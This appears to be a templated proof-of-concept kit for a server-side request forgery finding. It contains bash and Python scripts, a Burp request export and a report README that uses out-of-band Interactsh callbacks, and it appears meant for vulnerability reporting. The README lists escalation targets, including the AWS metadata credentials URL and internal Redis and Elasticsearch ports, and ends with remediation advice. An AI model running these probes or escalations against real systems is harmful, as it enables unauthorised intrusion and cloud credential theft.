---
type: ssrf
---

# SSRF PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
OOB_SESSION="{OOB_SESSION}"   # Generate a fresh session at https://app.interactsh.com
CANARY="{CANARY}"

echo "=== Step 1: Baseline (safe URL) ==="
curl -sS -X {METHOD} "${TARGET}{ENDPOINT}" \
  -H "Content-Type: application/json" \
  -d '{"url": "https://example.com/"}'
echo ""

echo "=== Step 2: OOB probe (server should fetch our canary URL) ==="
curl -sS -X {METHOD} "${TARGET}{ENDPOINT}" \
  -H "Content-Type: application/json" \
  -d "{\"url\": \"https://${OOB_SESSION}/probe-${CANARY}\"}"
echo ""

echo "=== Step 3: Wait 30 seconds for callback ==="
sleep 30

echo "=== Step 4: Check Interactsh for callback ==="
echo "Visit https://app.interactsh.com and search for '${CANARY}'"
echo "Expected: DNS query or HTTP request to ${OOB_SESSION} originating from target server IP"
echo ""
echo "If callback received: [VULNERABLE]"
echo "If no callback after 60s: [NOT_VULNERABLE]"
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

SSRF on {ENDPOINT} with OOB detection via Interactsh
"""
import json
import sys
import time
import urllib.request

import requests

TARGET = "https://{TARGET_HOST}"
OOB_SESSION = "{OOB_SESSION}"  # e.g. xxx.oast.me
CANARY = "{CANARY}"


def trigger_ssrf(url: str) -> requests.Response:
    return requests.request(
        method="{METHOD}",
        url=f"{TARGET}{ENDPOINT}",
        json={"url": url},
        timeout=15,
    )


def poll_interactsh(session: str, canary: str, timeout: int = 60) -> bool:
    """Poll Interactsh for callbacks containing canary.

    Replace with actual interactsh-client usage in production PoC.
    """
    print(f"Polling Interactsh for {session} (expecting '{canary}')...")
    print("(In practice, run `interactsh-client -token $TOKEN -json` locally)")
    return False  # placeholder; see below for real implementation


def main() -> int:
    # Step 1: baseline
    r_base = trigger_ssrf("https://example.com/")
    print(f"[baseline] status={r_base.status_code}")

    # Step 2: OOB probe
    oob_url = f"https://{OOB_SESSION}/probe-{CANARY}"
    r_oob = trigger_ssrf(oob_url)
    print(f"[oob_probe] status={r_oob.status_code} sent url={oob_url}")

    # Step 3: wait for callback
    time.sleep(30)

    # Step 4: check
    confirmed = poll_interactsh(OOB_SESSION, CANARY, timeout=60)
    if confirmed:
        print("[VULNERABLE] OOB callback received — target server fetched our canary URL")
        return 0
    else:
        print("[PENDING] Manually verify callback at https://app.interactsh.com/")
        return 2


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: SSRF (Server-Side Request Forgery)
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}` (parameter: `url`)
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The `url` parameter at `{ENDPOINT}` is fetched server-side without adequate
allowlist/blocklist enforcement. An attacker can redirect the server-side fetch
to arbitrary destinations including cloud metadata endpoints, internal services,
and attacker-controlled OOB listeners.

## Reproduction

### Prerequisites
1. A fresh Interactsh session from https://app.interactsh.com/ or self-hosted
2. `curl` + `python3 + requests`
3. `interactsh-client` for reliable callback polling

### Steps
1. Generate a fresh Interactsh session; note the `.oast.me` / `.interactsh.com` domain
2. Replace `{OOB_SESSION}` in `poc.sh` with your session host
3. Run:
   ```bash
   interactsh-client -token YOUR_TOKEN -json > /tmp/callbacks.log &
   bash poc.sh
   ```
4. After 60 seconds, check `/tmp/callbacks.log` for DNS/HTTP interactions
   containing `{CANARY}` originating from `{TARGET_HOST}`'s public IP

### Expected output

Interactsh log entry:
```json
{"protocol":"dns","q-type":"A","raw-request":"...{CANARY}...","remote-address":"<target_server_ip>"}
```

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact Escalation

Beyond the initial OOB proof:
- **Cloud metadata theft** (AWS IMDSv1): `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
- **Internal service access**: Redis (port 6379), Elasticsearch (9200), Actuator (`/actuator/env`)
- **Chain to RCE**: SSRF → exposed CI webhook → code execution

## Suggested Fix

1. **Allowlist approach**: only permit URLs whose hostname resolves to a specific set of IPs/domains
2. **Block loopback & link-local**: reject `127.0.0.0/8`, `169.254.0.0/16`, `10.0.0.0/8`, `::1/128`, etc. (after DNS resolution, not just string match)
3. **Disable redirects**: do not follow 3xx responses in the server-side fetcher
4. **Use a dedicated outbound proxy** that enforces the above policy
5. **For AWS EC2**: require IMDSv2 (session tokens), disabling IMDSv1
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>{METHOD}</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[{METHOD} {ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Content-Type: application/json

{"url": "https://{OOB_SESSION}/probe-{CANARY}"}
]]></request>
    <comment>SSRF — target server fetches OOB URL, verify callback in Interactsh</comment>
  </item>
</items>
```
